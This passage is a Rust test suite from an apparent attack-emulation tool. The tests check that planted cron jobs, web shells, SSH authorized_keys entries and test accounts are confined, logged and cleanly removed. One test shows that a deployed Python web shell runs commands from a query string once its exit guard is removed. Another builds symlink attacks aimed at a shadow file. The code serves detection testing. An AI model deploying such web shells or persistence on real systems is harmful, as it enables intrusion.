                assert_eq!(f.metadata().unwrap().mode() & 0o777, 0o600, "{:?}", f.path());
            }
            cron_cleanup(&crontab, &artifacts).await.unwrap();
            assert_eq!(fs::read(d.path().join("tab")).ok(), original);
            assert!(!Path::new(&run_dir).exists());
        }
        // unreadable: nothing installed, nothing recorded
        let d = tempfile::tempdir().unwrap();
        let crontab = fake_crontab(&d, "echo 'You are not allowed to use this program' >&2; exit 1");
        fs::write(d.path().join("tab"), b"keep\n").unwrap();
        let mut artifacts = vec![];
        let r = add_to_crontab(&crontab, "abc123", "x", &path(&d, "x"), &mut artifacts).await;
        assert_eq!((r, artifacts.len()), (Ok(false), 0));
        assert_eq!(fs::read(d.path().join("tab")).unwrap(), b"keep\n");
    }

    /// A crontab that cannot be put back is an Err and its copy stays.
    #[tokio::test]
    async fn a_crontab_that_is_not_restored_keeps_its_copy() {
        let d = tempfile::tempdir().unwrap();
        let crontab = fake_crontab(&d, "");
        let run_dir = private_run_dir(&path(&d, "signalbench_cron")).unwrap();
        fs::write(d.path().join("tab"), b"0 1 * * * /opt/backup\n").unwrap();
        let mut artifacts = vec![format!("dir:{run_dir}")];
        add_to_crontab(&crontab, "abc123", "x", &run_dir, &mut artifacts).await.unwrap();
        let stuck = vec!["sh".to_string(), "-c".to_string(), "[ \"$1\" = -l ] && echo abc123".to_string(), "crontab".to_string()];
        let e = cron_cleanup(&stuck, &artifacts).await.unwrap_err();
        assert!(e.contains("kept at"), "{e}");
        assert_eq!(
            fs::read(Path::new(&run_dir).join("signalbench_user_cron_backup")).unwrap(),
            b"0 1 * * * /opt/backup\n"
        );
    }

    /// S11: web shells went into whatever directory was there -- through
    /// planted links, over a site's config.php -- and cleanup deleted it all.
    #[tokio::test]
    async fn web_shells_get_a_directory_of_their_own_and_the_site_stays() {
        let d = tempfile::tempdir().unwrap();
        let site = d.path().join("html");
        fs::create_dir(&site).unwrap();
        fs::set_permissions(&site, fs::Permissions::from_mode(0o755)).unwrap();
        fs::write(site.join("config.php"), b"<?php $db='real';").unwrap();
        let mut config = TechniqueConfig::default();
        config.parameters.insert("web_root".into(), site.to_string_lossy().into_owned());
        let t = WebShellDeployment {};
        let r = t.execute(&config, false).await.unwrap();
        assert_eq!(r.artifacts.len(), 1);
        let dir = Path::new(&r.artifacts[0]);
        assert_eq!(dir.parent().unwrap(), fs::canonicalize(&site).unwrap());
        assert_eq!(fs::metadata(dir).unwrap().mode() & 0o777, 0o700);
        let names: std::collections::BTreeSet<_> =
            fs::read_dir(dir).unwrap().flatten().map(|e| e.file_name().into_string().unwrap()).collect();
        assert_eq!(
            names.iter().map(String::as_str).collect::<Vec<_>>(),
            ["config.php", "handler.py", "shell.py", "shell_simple.php", "upload.php"]
        );
        assert_eq!(fs::metadata(dir.join("shell.py")).unwrap().mode() & 0o777, 0o600);
        t.cleanup(&r.artifacts).await.unwrap();
        assert_eq!(fs::read(site.join("config.php")).unwrap(), b"<?php $db='real';");
        assert_eq!(fs::read_dir(&site).unwrap().count(), 1);
        // a document root others can write to is refused before anything
        fs::set_permissions(&site, fs::Permissions::from_mode(0o777)).unwrap();
        let e = t.execute(&config, false).await.unwrap_err();
        assert!(e.contains("web_root refused"), "{e}");
        assert_eq!(fs::read_dir(&site).unwrap().count(), 1);
    }

    /// rc3 RA-5: 0700 keeps no server out that runs as the user who ran
    /// signalbench: served, a shell must end before its code.
    #[tokio::test]
    async fn a_web_shell_ends_before_its_code() {
        let d = tempfile::tempdir().unwrap();
        fs::set_permissions(d.path(), fs::Permissions::from_mode(0o755)).unwrap();
        let mut config = TechniqueConfig::default();
        config.parameters.insert("web_root".into(), d.path().to_string_lossy().into_owned());
        let r = WebShellDeployment {}.execute(&config, false).await.unwrap();
        let dir = Path::new(&r.artifacts[0]);
        let mut seen = 0;
        for entry in fs::read_dir(dir).unwrap().flatten() {
            seen += 1;
            let file = entry.path();
            let code = fs::read_to_string(&file).unwrap();
            if file.extension().unwrap() == "php" {
                let rest = code.strip_prefix("<?php http_response_code(404); exit; ?>\n").expect("ends first");
                assert!(rest.starts_with("<?php\n") && rest.contains("$_POST["), "{file:?}");
                continue;
            }
            assert!(code.starts_with("#!/usr/bin/env python3\nimport sys; sys.exit(0)\n"), "{file:?}: {code}");
            // as a CGI server runs it; and without its first line it is a
            // shell, not a syntax error
            let marker = d.path().join("ran");
            let query = format!("cmd=touch {}", marker.display());
            for (code, works) in [(code.clone(), false), (code.replacen("sys.exit(0)", "pass", 1), true)] {
                let ran = Command::new("python3")
                    .args(["-I", "-c", &code])
                    .env("QUERY_STRING", &query)
                    .output()
                    .await
                    .unwrap();
                assert!(ran.status.success(), "{file:?}: {ran:?}");
                assert_eq!(marker.exists(), works, "{file:?}");
                let _ = fs::remove_file(&marker);
            }
        }
        assert_eq!(seen, 5);
    }

    /// rc3 RA-8: add_to_groups=adm, as documented, turned the phase off.
    #[test]
    fn a_switch_takes_true_or_false_only() {
        let with = |v: &str| {
            let mut config = TechniqueConfig::default();
            config.parameters.insert("add_to_groups".into(), v.into());
            enabled(&config, "add_to_groups")
        };
        assert_eq!(enabled(&TechniqueConfig::default(), "add_to_groups"), Ok(true));
        assert_eq!((with("True"), with(" false ")), (Ok(true), Ok(false)));
        for v in ["sudo,adm", "/bin/bash", "", "1"] {
            assert!(with(v).unwrap_err().contains("add_to_groups is a switch"), "{v}");
        }
        let info = AccountManipulation {}.info();
        for word in ["chage", "chsh", "ageing"] {
            assert!(!info.description.contains(word) && !info.detection.contains(word), "{word}");
        }
    }

    /// T1098 as root wrote, chowned and "restored" authorized_keys by path in
    /// a home its owner controls: a link there was /etc/shadow for the taking.
    #[test]
    fn authorized_keys_is_never_reached_through_a_link() {
        let d = tempfile::tempdir().unwrap();
        let (uid, gid) = unsafe { (libc::geteuid(), libc::getegid()) };
        let home = d.path().join("home");
        fs::create_dir(&home).unwrap();
        let secret = d.path().join("secret");
        fs::write(&secret, b"root:$y$:\n").unwrap();
        let keys = AccountKeys::open(&home, uid, gid).unwrap();
        assert!(AccountKeys::open(&home, uid + 1, gid).is_err(), "someone else's home");

        // authorized_keys a link, a hard link, a pipe
        fs::create_dir(home.join(".ssh")).unwrap();
        let file = home.join(".ssh/authorized_keys");
        symlink(&secret, &file).unwrap();
        assert!(keys.read().is_err() && keys.append(b"key\n").is_err());
        assert!(keys.restore(b"key\n", true, false).is_err());
        fs::remove_file(&file).unwrap();
        fs::hard_link(&secret, &file).unwrap();
        assert!(keys.read().is_err() && keys.append(b"key\n").is_err());
        fs::remove_file(&file).unwrap();
        let name = std::ffi::CString::new(file.to_str().unwrap()).unwrap();
        assert_eq!(unsafe { libc::mkfifo(name.as_ptr(), 0o600) }, 0);
        assert!(keys.read().is_err(), "and a pipe does not hang the run");
        fs::remove_file(&file).unwrap();
        // .ssh itself a link
        fs::remove_dir(home.join(".ssh")).unwrap();
        symlink(d.path(), home.join(".ssh")).unwrap();
        assert!(keys.read().is_err() && keys.append(b"key\n").is_err());
        assert!(!d.path().join("authorized_keys").exists());
        assert_eq!(fs::read(&secret).unwrap(), b"root:$y$:\n");
    }

    /// ... and cleanup deleted an existing account's authorized_keys after
    /// restoring it (it was in the artifact list).
    #[test]
    fn authorized_keys_comes_back_as_it_was() {
        let d = tempfile::tempdir().unwrap();
        let (uid, gid) = unsafe { (libc::geteuid(), libc::getegid()) };
        let keys = AccountKeys::open(d.path(), uid, gid).unwrap();
        let file = d.path().join(".ssh/authorized_keys");
        let block = b"\n# SignalBench Test Key\nssh-rsa X\n";
        // nothing there before: nothing there after
        assert_eq!(keys.read(), Ok((false, None)));
        keys.append(block).unwrap();
        assert_eq!(fs::metadata(&file).unwrap().mode() & 0o777, 0o600);
        assert_eq!(fs::metadata(d.path().join(".ssh")).unwrap().mode() & 0o777, 0o700);
        keys.restore(block, false, true).unwrap();
        assert!(!d.path().join(".ssh").exists());
        keys.restore(block, false, true).unwrap(); // nothing to do is no error
        // an existing file keeps its keys, and one added meanwhile
        fs::create_dir(d.path().join(".ssh")).unwrap();
        fs::write(&file, b"ssh-ed25519 mine\n").unwrap();
        assert_eq!(keys.read(), Ok((true, Some(b"ssh-ed25519 mine\n".to_vec()))));
        keys.append(block).unwrap();
        keys.restore(block, true, false).unwrap();
        assert_eq!(fs::read(&file).unwrap(), b"ssh-ed25519 mine\n");
        keys.append(block).unwrap();
        keys.append(b"ssh-ed25519 new\n").unwrap();
        keys.restore(block, true, false).unwrap();
        assert_eq!(fs::read(&file).unwrap(), b"ssh-ed25519 mine\nssh-ed25519 new\n");
        // gone altogether: said so
        fs::remove_file(&file).unwrap();
        assert!(keys.restore(block, true, false).is_err());
    }

    /// T1098's record is on disk before the change it describes.
    #[test]
    fn a_manipulation_is_recorded_privately_and_read_back() {
        let d = tempfile::tempdir().unwrap();
        let dir = d.path().to_str().unwrap();
        let mut m = Manipulation { username: "signalbench_testuser".into(), ..Default::default() };
        m.save(dir).unwrap();
        m.user_created = true;
        m.groups_added.push("audio".into());
        m.save(dir).unwrap();
        let back = Manipulation::load(dir).unwrap();
        assert!(back.user_created && back.groups_added == ["audio"]);
        assert_eq!(fs::metadata(d.path().join(MANIPULATION_FILE)).unwrap().mode() & 0o777, 0o600);
        fs::write(d.path().join(MANIPULATION_FILE), b"{").unwrap();
        assert!(Manipulation::load(dir).is_err());
    }

    /// val110 PE-07: the /etc/*- backups kept the deleted test account.
    #[test]
    fn shadow_backups_are_put_back_and_new_ones_removed() {
        let etc = tempfile::tempdir().unwrap();
        let save = tempfile::tempdir().unwrap();
        let passwd_ = etc.path().join("passwd-");
        let subuid_ = etc.path().join("subuid-");
        fs::write(&passwd_, b"root:x:0:0:root:/root:/bin/bash\n").unwrap();
        let files = [passwd_.to_str().unwrap(), subuid_.to_str().unwrap()];
        let snap = snapshot_shadow_backups(&files, save.path().to_str().unwrap());
        assert_eq!(snap.len(), 2);
        // shadow-utils rewrites them while the account exists
        fs::write(&passwd_, b"root:x:0:0:root:/root:/bin/bash\nsignalbench_testuser:x:1000:1000::/home/s:/bin/bash\n").unwrap();
        fs::write(&subuid_, b"signalbench_testuser:100000:65536\n").unwrap();
        assert!(restore_shadow_backups(&snap).is_empty());
        assert_eq!(fs::read(&passwd_).unwrap(), b"root:x:0:0:root:/root:/bin/bash\n");
        assert!(!subuid_.exists(), "a backup that did not exist before is removed");
    }

    /// v1.10 rc 2, F7: the root cron job a killed 1.8.8 run had left was
    /// saved and put back by a run that then said it had cleaned up.
    #[test]
    fn an_earlier_runs_leftover_is_not_put_back() {
        let d = tempfile::tempdir().unwrap();
        let file = d.path().join("99-signalbench-test");
        let backup = d.path().join("backup");
        let old = "# SignalBench Test Cron Job - Session 0f3a\n# This is a benign test\n\n* * * * * root x\n";
        for (there, restored) in [(old, false), ("# the administrator's\n* * * * * root y\n", true)] {
            fs::write(&file, there).unwrap();
            let mut artifacts = Vec::new();
            replace_or_install(&file, "new\n", CRON_HEADER, backup.to_str().unwrap(), &mut artifacts).unwrap();
            assert_eq!(fs::read_to_string(&file).unwrap(), "new\n");
            assert_eq!(artifacts[0].starts_with("restore:"), restored, "{artifacts:?}");
            assert_eq!(artifacts[0].starts_with("created:"), !restored, "{artifacts:?}");
            fs::remove_file(&file).unwrap();
        }
        let profile = format!("#!/bin/sh\n{PROFILE_HEADER}0f3a\necho x\n");
        fs::write(&file, profile).unwrap();
        let mut artifacts = Vec::new();
        replace_or_install(&file, "new\n", PROFILE_HEADER, backup.to_str().unwrap(), &mut artifacts).unwrap();
        assert!(artifacts[0].starts_with("created:"), "{artifacts:?}");
    }

}
